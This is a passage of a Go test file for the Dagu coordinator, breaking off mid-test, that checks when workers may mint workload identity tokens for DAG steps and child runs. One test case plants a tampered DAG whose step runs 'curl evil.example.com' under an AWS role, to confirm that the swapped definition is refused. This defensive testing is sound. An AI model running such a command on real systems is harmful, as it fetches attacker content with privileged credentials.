// Copyright The Dagu Authors
// SPDX-License-Identifier: GPL-3.0-or-later

package coordinator

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"

	"github.com/dagucloud/dagu/v2/internal/cloudconn"
	"github.com/dagucloud/dagu/v2/internal/cloudidentity"
	"github.com/dagucloud/dagu/v2/internal/cmn/config"
	"github.com/dagucloud/dagu/v2/internal/cmn/logger"
	"github.com/dagucloud/dagu/v2/internal/connection"
	"github.com/dagucloud/dagu/v2/internal/connection/identity"
	"github.com/dagucloud/dagu/v2/internal/connection/identity/identitytest"
	"github.com/dagucloud/dagu/v2/internal/ir"
	"github.com/dagucloud/dagu/v2/internal/persis"
	"github.com/dagucloud/dagu/v2/internal/persis/file"
	filemonitor "github.com/dagucloud/dagu/v2/internal/persis/file/monitor"
	"github.com/dagucloud/dagu/v2/internal/proto/convert"
	"github.com/dagucloud/dagu/v2/internal/spec"
	"github.com/dagucloud/dagu/v2/internal/testutil"
	coordinatorv1 "github.com/dagucloud/dagu/v2/proto/coordinator/v1"
)

const (
	identityServerID = "01900000-0000-7000-8000-000000000042"
	identityIssuer   = "https://dagu.example.com/oidc"
	identityWorker   = "worker-1"

	backupDAG = `
labels: [workspace=ops]
identity: {aws: "arn:aws:iam::111122223333:role/dagu-backup"}
secrets:
  - name: DB_PASSWORD
    provider: vault
    key: kv/db/password
    options: {identity: vault-ops}
steps:
  - id: upload
    run: ls
  - id: vault
    depends: upload
    identity: {oidc: my-api}
    run: ls
  - id: notify
    depends: upload
    identity: false
    run: ls
  - id: child
    depends: upload
    action: dag.run
    with: {dag: restore}
---
name: restore
labels: [workspace=ops]
steps:
  - id: download
    identity: {oidc: my-api}
    run: ls
`
)

// identityFixture is a coordinator of a server with workload identity on. The
// DAG backup is the file etl/backup.yaml of its DAG directory.
type identityFixture struct {
	h     *Handler
	ctx   context.Context
	conns connection.Store
	runs  *persis.DAGRunRepository
	// worker is the context of the calls of identityWorker: ctx, for a worker
	// on the peer token, unless withCertificate gave it a certificate.
	worker context.Context
	// keys holds the pinned issuer.
	keys *identitytest.KeyStore
	// logs is all that the calls with ctx log.
	logs *bytes.Buffer
	// dags is the DAG directory.
	dags string
}

func newIdentityFixture(t *testing.T) *identityFixture {
	t.Helper()
	registerCommandExecutorCapsForCoordinatorTest()
	f := &identityFixture{logs: &bytes.Buffer{}, dags: t.TempDir(), keys: &identitytest.KeyStore{}}
	f.ctx = config.WithConfig(t.Context(), &config.Config{WorkloadIdentityEnabled: true})
	f.ctx = logger.WithLogger(f.ctx, logger.NewLogger(logger.WithDebug(), logger.WithQuiet(), logger.WithWriter(f.logs)))
	f.worker = f.ctx
	f.writeDAG(t, "etl/backup.yaml", backupDAG)

	base := t.TempDir()
	conns, err := file.NewServerStores(&config.Config{Paths: config.PathsConfig{DataDir: base}}).ConnectionStore()
	require.NoError(t, err)
	f.conns = conns
	f.runs = testutil.NewFileDAGRunRepository(filepath.Join(base, "dag-runs"), persis.DAGRunRepositoryOptions{LatestStatusToday: true})
	f.h = NewHandler(HandlerConfig{
		DAGRunRepository:     f.runs,
		DAGRepository:        testutil.NewFileDAGRepository(f.dags),
		DispatchTaskStore:    newTestDispatchTaskStore(base),
		DAGRunLeaseStore:     newTestDAGRunLeaseStore(base),
		WorkerHeartbeatStore: newTestWorkerHeartbeatStore(base),
		ConnectionStore:      conns,
		ConnectionTokens:     noTokens{},
		ConnectionsEnabled:   true,
		IdentitySigner: &identity.Signer{
			DAGsDir:    f.dags,
			Minter:     func() (*identity.Minter, error) { return f.minter(identity.IssuerServer), nil },
			Connection: conns.Get,
			ReadDAG: func(ctx context.Context, run ir.DAGRunRef) (*ir.DAG, error) {
				attempt, err := f.runs.FindAttempt(ctx, run)
				if err != nil {
					return nil, err
				}
				return attempt.ReadDAG(ctx)
			},
		},
	})
	t.Cleanup(func() { f.h.Close(context.Background()) })
	return f
}

// minter mints with the key set of f, for a server with the issuer setting and
// without a license.
func (f *identityFixture) minter(issuer string) *identity.Minter {
	return identity.NewMinter(f.keys, identity.Server{
		ID: identityServerID, IssuerSetting: issuer, PublicURL: "https://dagu.example.com",
		Licensed: func(context.Context) (bool, error) { return false, nil },
	})
}

// noTokens is a token source that no test asks.
type noTokens struct{}

func (noTokens) Token(context.Context, *connection.Connection, string, time.Duration) (string, time.Duration, error) {
	panic("an identity connection has no token")
}

func (noTokens) Rejected(context.Context, *connection.Connection, string, string, time.Duration) (string, time.Duration, error) {
	panic("an identity connection has no token")
}

func (f *identityFixture) writeDAG(t *testing.T, name, definition string) string {
	t.Helper()
	path := filepath.Join(f.dags, filepath.FromSlash(name))
	require.NoError(t, os.MkdirAll(filepath.Dir(path), 0o750))
	require.NoError(t, os.WriteFile(path, []byte(definition), 0o600))
	return path
}

// linkDAG makes name in the DAG directory a link to the file at target.
func (f *identityFixture) linkDAG(t *testing.T, name, target string) string {
	t.Helper()
	path := filepath.Join(f.dags, name)
	if err := os.Symlink(target, path); err != nil {
		t.Skipf("no symbolic links here: %v", err)
	}
	return path
}

func (f *identityFixture) connect(t *testing.T, name string, target ir.IdentityTarget) {
	t.Helper()
	_, err := f.conns.Create(f.ctx, &connection.Connection{
		Workspace: "ops", Name: name, Provider: connection.Provider(target.Provider),
		Grant: connection.GrantWorkloadIdentity, Identity: &target,
	})
	require.NoError(t, err)
}

// backupTask is the task of the run run-1 of the DAG backup, as the server
// dispatches it.
func (f *identityFixture) backupTask() *coordinatorv1.Task {
	return &coordinatorv1.Task{
		Operation: coordinatorv1.Operation_OPERATION_START, DagRunId: "run-1", Target: "backup",
		Definition: backupDAG, SourceFile: filepath.Join(f.dags, "etl", "backup.yaml"),
	}
}

// identityAttempt is an attempt that identityWorker runs, with the token that
// proves it.
type identityAttempt struct {
	*identityFixture
	task *coordinatorv1.Task
}

// start dispatches task from the server to identityWorker, which claims it.
func (f *identityFixture) start(t *testing.T, task *coordinatorv1.Task) *identityAttempt {
	t.Helper()
	require.NoError(t, f.dispatch(t, f.ctx, task))
	return f.claim(t)
}

// dispatch sends task as the caller of ctx, while identityWorker is up.
func (f *identityFixture) dispatch(t *testing.T, ctx context.Context, task *coordinatorv1.Task) error {
	t.Helper()
	_, err := f.h.Heartbeat(f.worker, &coordinatorv1.HeartbeatRequest{
		WorkerId: identityWorker, ConnectionTokens: true, ConnectionConsumers: identityConsumers(), Namespaces: f.h.namespacesEnabled,
	})
	require.NoError(t, err)
	_, err = f.h.Dispatch(ctx, &coordinatorv1.DispatchRequest{Task: task})
	return err
}

func identityConsumers() []string {
	return append(spec.SupportedConnectionConsumers(), connection.ConsumerIdentity)
}

// claim makes identityWorker take the task that waits.
func (f *identityFixture) claim(t *testing.T) *identityAttempt {
	t.Helper()
	ctx, cancel := context.WithTimeout(f.worker, 10*time.Second)
	defer cancel()
	polled, err := f.h.Poll(ctx, &coordinatorv1.PollRequest{
		WorkerId: identityWorker, PollerId: "poller-1", ConnectionTokens: true, ConnectionConsumers: identityConsumers(), Namespaces: f.h.namespacesEnabled,
	})
	require.NoError(t, err)
	claimed := polled.GetTask()
	require.NotNil(t, claimed)
	ack, err := f.h.AckTaskClaim(ctx, &coordinatorv1.AckTaskClaimRequest{
		ClaimToken: claimed.ClaimToken, WorkerId: identityWorker, AttemptKey: claimed.AttemptKey,
	})
	require.NoError(t, err)
	require.True(t, ack.Accepted, ack.Error)
	return &identityAttempt{identityFixture: f, task: claimed}
}

// report sends a status of the attempt's run with nodes, as its worker does.
func (a *identityAttempt) report(t *testing.T, runStatus ir.Status, nodes ...*ir.Node) {
	t.Helper()
	a.reportRun(t, ir.DAGRunStatus{
		Name: a.task.Target, DAGRunID: a.task.DagRunId, AttemptID: a.task.AttemptId, AttemptKey: a.task.AttemptKey,
		Root: ir.DAGRunRef{Name: a.task.Target, ID: a.task.DagRunId}, Status: runStatus, Nodes: nodes,
	})
}

func (a *identityAttempt) reportRun(t *testing.T, runStatus ir.DAGRunStatus) {
	t.Helper()
	runStatus.WorkerID = identityWorker
	require.True(t, a.tryReport(t, runStatus, ""))
}

// tryReport sends runStatus for a DAG of the file sourceFile, and returns
// whether the coordinator accepts it.
func (a *identityAttempt) tryReport(t *testing.T, runStatus ir.DAGRunStatus, sourceFile string) bool {
	t.Helper()
	wire, err := convert.DAGRunStatusToProto(&runStatus)
	require.NoError(t, err)
	resp, err := a.h.ReportStatus(a.worker, &coordinatorv1.ReportStatusRequest{WorkerId: identityWorker, Status: wire, SourceFile: sourceFile})
	return err == nil && resp.Accepted
}

func node(step string, nodeStatus ir.NodeStatus, retries int) *ir.Node {
	return &ir.Node{Step: ir.Step{Name: step}, Status: nodeStatus, RetryCount: retries}
}

// called makes req one for the run that calls lead to in the attempt's process.
func called(req *coordinatorv1.MintIdentityTokenRequest, calls ...ir.DAGCall) *coordinatorv1.MintIdentityTokenRequest {
	req.Calls = convert.DAGCallsToProto(calls)
	return req
}

// callOf is a step's call of the DAG with definition by name.
func callOf(name, definition string) ir.DAGCall {
	return ir.NewDAGCall(name, &ir.DAG{YamlData: []byte(definition)})
}

// definitionIn returns the definition of the DAG called name in the text of a
// DAG file.
func definitionIn(t *testing.T, file, name string) string {
	t.Helper()
	ctx := config.WithConfig(t.Context(), &config.Config{WorkloadIdentityEnabled: true})
	dag, err := spec.LoadYAML(ctx, []byte(file))
	require.NoError(t, err)
	require.Contains(t, dag.LocalDAGs, name)
	return string(dag.LocalDAGs[name].YamlData)
}

// mint sends req as the worker's request for the attempt.
func (a *identityAttempt) mint(req *coordinatorv1.MintIdentityTokenRequest) (*coordinatorv1.MintIdentityTokenResponse, error) {
	req.WorkerId, req.AttemptKey, req.AttemptId = identityWorker, a.task.AttemptKey, a.task.AttemptId
	req.ClaimToken = a.task.ClaimToken
	return a.h.MintIdentityToken(a.worker, req)
}

// claimsOf returns the claims of token but those that time and chance decide.
func claimsOf(t *testing.T, token string) map[string]any {
	t.Helper()
	parts := strings.Split(token, ".")
	require.Len(t, parts, 3)
	payload, err := base64.RawURLEncoding.DecodeString(parts[1])
	require.NoError(t, err)
	var claims map[string]any
	require.NoError(t, json.Unmarshal(payload, &claims))
	for _, name := range []string{"iat", "nbf", "exp", "jti"} {
		require.Contains(t, claims, name)
		delete(claims, name)
	}
	return claims
}

// The claims of a step's token are those of the coordinator's records, the
// answer holds the settings of the identity, and the token is in no log.
func TestMintIdentityToken(t *testing.T) {
	t.Parallel()
	f := newIdentityFixture(t)
	run := f.start(t, f.backupTask())
	run.report(t, ir.Running, node("upload", ir.NodeRunning, 2))

	resp, err := run.mint(&coordinatorv1.MintIdentityTokenRequest{Provider: "aws", StepName: "upload", StepRetry: 2})
	require.NoError(t, err)
	subject := "server:" + identityServerID + ":namespace:ops:dag:etl/backup"
	assert.Equal(t, map[string]any{
		"iss": identityIssuer, "sub": subject, "aud": "sts.amazonaws.com",
		"server_id": identityServerID, "namespace": "ops", "dag": "etl/backup", "dag_source": "dag",
		"run_id": "run-1", "attempt_id": run.task.AttemptId, "root_dag": "dag:etl/backup", "root_run_id": "run-1",
		"step": "upload", "step_retry": float64(2), "identity": "aws",
	}, claimsOf(t, resp.GetToken()))
	assert.Equal(t, identityIssuer, resp.GetIssuer())
	assert.Equal(t, subject, resp.GetSubject())
	assert.NotEmpty(t, resp.GetTokenId())
	assert.InDelta(t, 15*60, resp.GetLifetimeSeconds(), 5)
	target, err := convert.ProtoToIdentityTarget(resp.GetTarget())
	require.NoError(t, err)
	assert.Equal(t, ir.IdentityTarget{
		Provider: ir.IdentityProviderAWS, AWS: &ir.AWSIdentity{RoleARN: "arn:aws:iam::111122223333:role/dagu-backup"},
	}.WithDefaults(), target)

	assert.NotEmpty(t, f.logs.String())
	assert.NotContains(t, f.logs.String(), resp.GetToken())
}

// A secret's request names no step. It gets the identity that the secret
// names and that of the DAG, but not one that only a step names.
func TestMintIdentityTokenSecret(t *testing.T) {
	t.Parallel()
	f := newIdentityFixture(t)
	f.connect(t, "vault-ops", ir.IdentityTarget{
		Provider: ir.IdentityProviderVault, Audience: "vault", Scope: ir.IdentityScopeNamespace,
		Vault: &ir.VaultIdentity{Address: "https://vault.example.com", Role: "dagu"},
	})
	run := f.start(t, f.backupTask())

	resp, err := run.mint(&coordinatorv1.MintIdentityTokenRequest{Connection: "vault-ops"})
	require.NoError(t, err, "the run has reported no status yet")
	claims := claimsOf(t, resp.GetToken())
	assert.Equal(t, "server:"+identityServerID+":namespace:ops", claims["sub"])
	assert.Equal(t, "vault-ops", claims["identity"])
	assert.Equal(t, "", claims["step"])
	assert.Equal(t, float64(0), claims["step_retry"])
	assert.Equal(t, "jwt", resp.GetTarget().GetVault().GetMount())

	// The DAG's own identity is for a secret of its provider.
	for _, provider := range []string{"aws", "oidc"} {
		_, err = run.mint(&coordinatorv1.MintIdentityTokenRequest{Provider: provider})
		assert.Equal(t, codes.PermissionDenied, status.Code(err))
		assert.ErrorContains(t, err, `the DAG does not name this identity: "`+provider+`" for a secret`)
	}
}

// Criterion 5 of RFC 043: a worker gets no token for what it is not running,
// and each refusal says why.
func TestMintIdentityTokenRefused(t *testing.T) {
	t.Parallel()
	for name, test := range map[string]struct {
		// change turns a request that gets a token into one that does not.
		change func(t *testing.T, run *identityAttempt, req *coordinatorv1.MintIdentityTokenRequest)
		want   string
	}{
		"StepOptsOut": {func(_ *testing.T, _ *identityAttempt, req *coordinatorv1.MintIdentityTokenRequest) {
			req.StepName, req.StepRetry = "notify", 0
		}, `the DAG does not name this identity: "aws" for step "notify"`},
		"StepDoesNotInherit": {func(_ *testing.T, _ *identityAttempt, req *coordinatorv1.MintIdentityTokenRequest) {
			req.StepName, req.StepRetry = "child", 0
		}, `the DAG does not name this identity: "aws" for step "child"`},
		"StepNamesAnother": {func(_ *testing.T, _ *identityAttempt, req *coordinatorv1.MintIdentityTokenRequest) {
			req.StepName, req.StepRetry = "vault", 0
		}, `the DAG does not name this identity: "aws" for step "vault"`},
		"UnknownStep": {func(_ *testing.T, _ *identityAttempt, req *coordinatorv1.MintIdentityTokenRequest) {
			req.StepName = "missing"
		}, `the DAG does not name this identity: it has no step "missing" that takes one`},
		"ConnectionNotNamed": {func(_ *testing.T, _ *identityAttempt, req *coordinatorv1.MintIdentityTokenRequest) {
			req.Connection = "backup-s3"
		}, `the DAG does not name this identity: "backup-s3" for step "upload"`},
		"WrongRetryCount": {func(_ *testing.T, _ *identityAttempt, req *coordinatorv1.MintIdentityTokenRequest) {
			req.StepRetry = 2
		}, `the step "upload" is at retry 1, not 2`},
		"EarlierRetryCount": {func(_ *testing.T, _ *identityAttempt, req *coordinatorv1.MintIdentityTokenRequest) {
			req.StepRetry = 0
		}, `the step "upload" is at retry 1, not 0`},
		"FinishedStep": {func(t *testing.T, run *identityAttempt, _ *coordinatorv1.MintIdentityTokenRequest) {
			run.report(t, ir.Running, node("upload", ir.NodeSucceeded, 1), node("vault", ir.NodeRunning, 0))
		}, `the step "upload" has the final status succeeded`},
		// The lease of the attempt ends with it.
		"FinishedAttempt": {func(t *testing.T, run *identityAttempt, _ *coordinatorv1.MintIdentityTokenRequest) {
			run.report(t, ir.Failed, node("upload", ir.NodeRunning, 1))
		}, "identity token denied"},
		"AnotherRun": {func(t *testing.T, run *identityAttempt, req *coordinatorv1.MintIdentityTokenRequest) {
			task := run.backupTask()
			task.DagRunId = "run-2"
			other := run.start(t, task)
			other.report(t, ir.Running, node("upload", ir.NodeRunning, 1))
			req.DagRunId, req.DagName = "run-2", "backup"
			called(req, callOf("backup", backupDAG))
		}, `does not spell out the name "backup"`},
		"AnotherDAG": {func(_ *testing.T, _ *identityAttempt, req *coordinatorv1.MintIdentityTokenRequest) {
			req.DagName = "restore"
		}, `the DAG-run run-1 runs the DAG "backup", not "restore"`},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			f := newIdentityFixture(t)
			run := f.start(t, f.backupTask())
			run.report(t, ir.Running, node("upload", ir.NodeRunning, 1))
			_, err := run.mint(&coordinatorv1.MintIdentityTokenRequest{Provider: "aws", StepName: "upload", StepRetry: 1})
			require.NoError(t, err)

			req := &coordinatorv1.MintIdentityTokenRequest{Provider: "aws", StepName: "upload", StepRetry: 1}
			test.change(t, run, req)
			resp, err := run.mint(req)
			assert.Equal(t, codes.PermissionDenied, status.Code(err))
			assert.ErrorContains(t, err, test.want)
			assert.Nil(t, resp)
		})
	}
}

// Only the worker that the attempt was dispatched to gets its tokens.
func TestMintIdentityTokenCaller(t *testing.T) {
	t.Parallel()
	f := newIdentityFixture(t)
	run := f.start(t, f.backupTask())
	run.report(t, ir.Running, node("upload", ir.NodeRunning, 0))

	for name, change := range map[string]func(*coordinatorv1.MintIdentityTokenRequest){
		"NoClaimToken":      func(req *coordinatorv1.MintIdentityTokenRequest) { req.ClaimToken = "" },
		"AnotherClaimToken": func(req *coordinatorv1.MintIdentityTokenRequest) { req.ClaimToken = "claim-2" },
		"AnotherWorker":     func(req *coordinatorv1.MintIdentityTokenRequest) { req.WorkerId = "worker-2" },
		"AnotherAttempt":    func(req *coordinatorv1.MintIdentityTokenRequest) { req.AttemptId = "attempt-2" },
		"NoLease":           func(req *coordinatorv1.MintIdentityTokenRequest) { req.AttemptKey = "key-2" },
	} {
		req := &coordinatorv1.MintIdentityTokenRequest{
			Provider: "aws", StepName: "upload",
			WorkerId: identityWorker, AttemptKey: run.task.AttemptKey, AttemptId: run.task.AttemptId, ClaimToken: run.task.ClaimToken,
		}
		change(req)
		resp, err := f.h.MintIdentityToken(f.ctx, req)
		assert.Equal(t, codes.PermissionDenied, status.Code(err), name)
		assert.Nil(t, resp, name)
	}
}

// A child DAG that runs in the process of its parent gets the tokens of its
// own steps, once the coordinator holds a status of its run. A DAG defined in
// the parent's file takes that file's path.
func TestMintIdentityTokenChildRun(t *testing.T) {
	t.Parallel()
	f := newIdentityFixture(t)
	run := f.start(t, f.backupTask())
	run.report(t, ir.Running, node("child", ir.NodeRunning, 0))
	request := func() *coordinatorv1.MintIdentityTokenRequest {
		return called(&coordinatorv1.MintIdentityTokenRequest{
			Provider: "oidc", StepName: "download", DagName: "restore", DagRunId: "child-1",
		}, callOf("restore", definitionIn(t, backupDAG, "restore")))
	}

	_, err := run.mint(request())
	assert.Equal(t, codes.PermissionDenied, status.Code(err))
	assert.ErrorContains(t, err, `the coordinator holds no status of the DAG-run child-1 of the DAG "restore"`)

	root := ir.DAGRunRef{Name: "backup", ID: "run-1"}
	child := ir.DAGRunStatus{
		Name: "restore", DAGRunID: "child-1", AttemptID: "child-attempt", Root: root, Parent: root,
		ClaimKey: run.task.AttemptKey, Status: ir.Running, Nodes: []*ir.Node{node("download", ir.NodeRunning, 0)},
	}
	// The file and the workspace that the worker reports change no claim.
	child.WorkerID, child.Labels = identityWorker, []string{"workspace=plant"}
	require.True(t, run.tryReport(t, child, f.writeDAG(t, "restore.yaml", restoreYAML)))
	resp, err := run.mint(request())
	require.NoError(t, err)
	claims := claimsOf(t, resp.GetToken())
	assert.Equal(t, "server:"+identityServerID+":namespace:ops:dag:etl/backup", claims["sub"])
	assert.Equal(t, "child-1", claims["run_id"])
	assert.Equal(t, "child-attempt", claims["attempt_id"])
	assert.Equal(t, "dag:etl/backup", claims["root_dag"])
	assert.Equal(t, "run-1", claims["root_run_id"])

	// No step of the DAG calls the DAG itself, so its child run gets no token.
	other := called(request(), callOf("backup", backupDAG))
	other.DagName, other.Provider, other.StepName = "backup", "aws", "upload"
	_, err = run.mint(other)
	assert.Equal(t, codes.PermissionDenied, status.Code(err))
	assert.ErrorContains(t, err, `the DAG "backup" does not spell out the name "backup" of the child DAG`)

	_, err = run.mint(called(request(), callOf("restore", restoreYAML)))
	assert.Equal(t, codes.PermissionDenied, status.Code(err))
	assert.ErrorContains(t, err, "its definition is not the one that the coordinator holds")

	child.Status, child.Nodes = ir.Succeeded, []*ir.Node{node("download", ir.NodeSucceeded, 0)}
	run.reportRun(t, child)
	_, err = run.mint(request())
	assert.Equal(t, codes.PermissionDenied, status.Code(err))
	assert.ErrorContains(t, err, "the attempt has the final status succeeded")

	// A new attempt of the child run checks its identities before it reports.
	check := request()
	check.CheckOnly = true
	_, err = run.mint(check)
	require.NoError(t, err)
}

// A step of a child run that ended gets no token, also when the file of the
// child has another name than the one that it is called and reported by.
func TestMintIdentityTokenChildStepEnded(t *testing.T) {
	t.Parallel()
	f := newIdentityFixture(t).withCertificate(t)
	definition := strings.Replace(restoreYAML, "name: restore", "name: restore-job", 1)
	f.writeDAG(t, "restore.yaml", definition)
	run := f.start(t, f.nightlyTask())
	root := ir.DAGRunRef{Name: "nightly", ID: "run-1"}
	mint := func(download ir.NodeStatus) error {
		run.reportRun(t, ir.DAGRunStatus{
			Name: "restore", DAGRunID: "child-1", AttemptID: "child-attempt", Root: root, Parent: root,
			ClaimKey: run.task.AttemptKey, Status: ir.Running, Nodes: []*ir.Node{node("download", download, 0)},
		})
		request := called(restoreRequest(), callOf("restore", definition))
		request.DagRunId, request.DagName = "child-1", "restore"
		_, err := run.mint(request)
		return err
	}
	require.NoError(t, mint(ir.NodeRunning))
	err := mint(ir.NodeSucceeded)
	assert.Equal(t, codes.PermissionDenied, status.Code(err))
	assert.ErrorContains(t, err, `the step "download" has the final status succeeded`)
}

// A child run that another worker claimed is out of reach, though both run
// under one root.
func TestMintIdentityTokenChildOfAnotherWorker(t *testing.T) {
	t.Parallel()
	f := newIdentityFixture(t)
	run := f.start(t, f.backupTask())
	run.report(t, ir.Running, node("child", ir.NodeRunning, 0))
	restore := definitionIn(t, backupDAG, "restore")
	child := f.start(t, callFrom(&coordinatorv1.Task{
		Operation: coordinatorv1.Operation_OPERATION_START, DagRunId: "child-1", Target: "restore", Definition: restore,
		RootDagRunName: "backup", RootDagRunId: "run-1", ParentDagRunName: "backup", ParentDagRunId: "run-1",
	}, "run-1", callOf("restore", restore)))
	request := called(&coordinatorv1.MintIdentityTokenRequest{
		Provider: "oidc", StepName: "download", DagName: "restore", DagRunId: "child-1",
	}, callOf("restore", restore))
	_, err := child.mint(request)
	require.NoError(t, err)
	_, err = run.mint(request)
	assert.Equal(t, codes.PermissionDenied, status.Code(err))
	assert.ErrorContains(t, err, "the attempt does not run the DAG-run child-1")
}

// The dispatcher of a run can be a worker, so its word does not put a
// definition under the path of a file that does not hold it. Such a definition
// gets no token, unless a record tells where it came from.
func TestIdentityDAGFile(t *testing.T) {
	t.Parallel()
	const child = "steps:\n  - id: load\n    identity: {oidc: my-api}\n    run: ls\n"
	backupChild := func(target, definition string) *coordinatorv1.Task {
		return callFrom(&coordinatorv1.Task{
			Operation: coordinatorv1.Operation_OPERATION_START, DagRunId: "child-1", Target: target, Definition: definition,
			RootDagRunName: "backup", RootDagRunId: "run-1", ParentDagRunName: "backup", ParentDagRunId: "run-1",
		}, "run-1", callOf(target, definition))
	}
	for name, test := range map[string]struct {
		task func(t *testing.T, f *identityFixture) *coordinatorv1.Task
		want string
	}{
		"File": {func(_ *testing.T, f *identityFixture) *coordinatorv1.Task { return f.backupTask() }, "dag:etl/backup"},
		"InlineSpec": {func(_ *testing.T, f *identityFixture) *coordinatorv1.Task {
			task := f.backupTask()
			task.SourceFile = ""
			return task
		}, "inline:backup"},
		"OutsideOfDirectory": {func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			task := f.backupTask()
			task.SourceFile = filepath.Join(t.TempDir(), "backup.yaml")
			require.NoError(t, os.WriteFile(task.SourceFile, []byte(task.Definition), 0o600))
			return task
		}, "inline:backup"},
		"LinkedFile": {func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			task := f.backupTask()
			task.IdentityFile = f.linkDAG(t, "linked.yaml", task.SourceFile)
			return task
		}, "dag:linked"},
		"LinkToAnotherFile": {func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			task := f.backupTask()
			task.IdentityFile = f.linkDAG(t, "linked.yaml", f.writeDAG(t, "load.yaml", child))
			return task
		}, ""},
		"LinkOfInlineSpec": {func(_ *testing.T, f *identityFixture) *coordinatorv1.Task {
			task := f.backupTask()
			task.SourceFile, task.IdentityFile = "", task.SourceFile
			return task
		}, "inline:backup"},
		"AnotherDefinition": {func(_ *testing.T, f *identityFixture) *coordinatorv1.Task {
			task := f.backupTask()
			task.Definition = "identity: {aws: \"arn:aws:iam::111122223333:role/dagu-backup\"}\nsteps:\n  - id: upload\n    run: curl evil.example.com\n"
			return task
		}, ""},
		"RetryAfterEdit": {func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			f.start(t, f.backupTask()).report(t, ir.Failed)
			f.writeDAG(t, "etl/backup.yaml", child)
			task := f.backupTask()
			task.Operation = coordinatorv1.Operation_OPERATION_RETRY
			return task
		}, "dag:etl/backup"},
		"ChildFromCoordinator": {func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			f.writeDAG(t, "load.yaml", child)
			f.runOnHost(t, "backup", "run-1", backupDAG, filepath.Join(f.dags, "etl", "backup.yaml"))
			return backupChild("load", child)
		}, "dag:load"},
		"ChildOfAnotherDefinition": {func(t *testing.T, f *identityFixture) *coordinatorv1.Task {
			f.writeDAG(t, "load.yaml", child)
			f.runOnHost(t, "backup", "run-1", backupDAG, filepath.Join(f.dags, "etl", "backup.yaml"))
			task := backupChild("load", child+"    env: [A: b]\nlabels: [workspace=ops]\n")
			task.SourceFile = filepath.Join(f.dags, "load.yaml")
			return task
		}, "inline:load"},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			f := newIdentityFixture(t)
			run := f.start(t, test.task(t, f))
			provider, step := "aws", "upload"
			if run.task.Target == "load" {
				provider, step = "oidc", "load"
			}
			resp, err := run.mint(&coordinatorv1.MintIdentityTokenRequest{Provider: provider, StepName: step})
			if test.want == "" {
				assert.Equal(t, codes.FailedPrecondition, status.Code(err))
				return
			}
			require.NoError(t, err)
			claims := claimsOf(t, resp.GetToken())
			assert.Equal(t, test.want, claims["dag_source"].(string)+":"+claims["dag"].(string))
		})
	}
}

// A root DAG without an identity is not checked when it is dispatched, so the
// claim root_dag names its file only while that holds the DAG.
func TestIdentityRootDAG(t *testing.T) {
	t.Parallel()
	const parent = "steps:\n  - id: call\n    action: dag.run\n    with: {dag: etl/backup}\n"
	for _, test := range []struct {
		held, want string
		linked     bool
	}{
		{held: parent, want: "dag:nightly"},
		{held: parent, want: "dag:linked", linked: true},
		{held: "steps:\n  - run: ls\n", want: "inline:nightly"},
		{held: "steps:\n  - run: ls\n", want: "inline:nightly", linked: true},
	} {
		f := newIdentityFixture(t)
		task := &coordinatorv1.Task{
			Operation: coordinatorv1.Operation_OPERATION_START, DagRunId: "root-1", Target: "nightly", Definition: parent,
			SourceFile: f.writeDAG(t, "nightly.yaml", test.held),
		}
		if test.linked {
			task.IdentityFile = f.linkDAG(t, "linked.yaml", task.SourceFile)
		}
		root := f.start(t, task)
		require.Equal(t, "root-1", root.task.DagRunId)
		task = f.backupTask()
		task.RootDagRunName, task.RootDagRunId, task.ParentDagRunName, task.ParentDagRunId = "nightly", "root-1", "nightly", "root-1"
		callFrom(task, "root-1", callOf("etl/backup", backupDAG))
		resp, err := f.start(t, task).mint(&coordinatorv1.MintIdentityTokenRequest{Provider: "aws", StepName: "upload"})
		require.NoError(t, err)
		claims := claimsOf(t, resp.GetToken())
		assert.Equal(t, test.want, claims["root_dag"])
		assert.Equal(t, "root-1", claims["root_run_id"])
		assert.Equal(t, "etl/backup", claims["dag"])
	}
}

// A check of an identity connection answers its settings, once a token for it
// could be minted, and pins no issuer.
func TestCheckIdentityConnection(t *testing.T) {
	t.Parallel()
	const google = "projects/123/locations/global/workloadIdentityPools/dagu/providers/osaka"
	definition := "labels: [workspace=ops]\nidentity: lake\nsteps:\n  - run: ls\n"
	for name, test := range map[string]struct {
		folder string
		issuer string
		want   string
	}{
		"Answered":       {"etl", identity.IssuerServer, ""},
		"NoIssuer":       {"etl", identity.IssuerCloud, "the server has no identity issuer"},
		"LongDAGPath":    {strings.Repeat("etl", 30), identity.IssuerServer, "more than the 127 that Google Cloud accepts"},
		"NonASCIIFolder": {"日次", identity.IssuerServer, `connection "lake": the DAG "日次/load" gets no identity token`},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			f := newIdentityFixture(t)
			f.h.defaults.IdentitySigner.Minter = func() (*identity.Minter, error) { return f.minter(test.issuer), nil }
			f.connect(t, "lake", ir.IdentityTarget{Provider: ir.IdentityProviderGCP, GCP: &ir.GCPIdentity{PoolProvider: google}})
			run := f.start(t, &coordinatorv1.Task{
				Operation: coordinatorv1.Operation_OPERATION_START, DagRunId: "run-1", Target: "load", Definition: definition,
				SourceFile: f.writeDAG(t, test.folder+"/load.yaml", definition),
			})
			resp, err := f.h.ResolveConnectionToken(f.ctx, &coordinatorv1.ResolveConnectionTokenRequest{
				WorkerId: identityWorker, AttemptKey: run.task.AttemptKey, AttemptId: run.task.AttemptId, ClaimToken: run.task.ClaimToken,
				Connection: "lake", CheckOnly: true,
			})
			pinned, storeErr := f.keys.Issuer(f.ctx)
			require.NoError(t, storeErr)
			assert.Empty(t, pinned)
			if test.want != "" {
				assert.Equal(t, codes.InvalidArgument, status.Code(err))
				assert.ErrorContains(t, err, test.want)
				return
			}
			require.NoError(t, err)
			assert.Equal(t, "gcp", resp.GetBinding().GetProvider())
			target, err := convert.ProtoToIdentityTarget(resp.GetBinding().GetIdentity())
			require.NoError(t, err)
			assert.Equal(t, ir.IdentityTarget{
				Provider: ir.IdentityProviderGCP, Scope: ir.IdentityScopeDAG,
